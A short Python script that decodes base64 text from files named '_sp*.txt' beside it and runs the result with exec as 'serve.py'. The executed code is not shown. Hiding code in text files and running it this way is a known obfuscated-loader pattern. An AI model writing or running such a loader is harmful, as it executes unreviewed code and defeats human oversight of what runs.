import base64, glob, os
data=b''
for f in sorted(glob.glob(os.path.join(os.path.dirname(os.path.abspath(__file__)),"_sp*.txt"))):
    with open(f) as fh: data += base64.b64decode(''.join(fh.read().split()))
exec(compile(data,'serve.py','exec'))
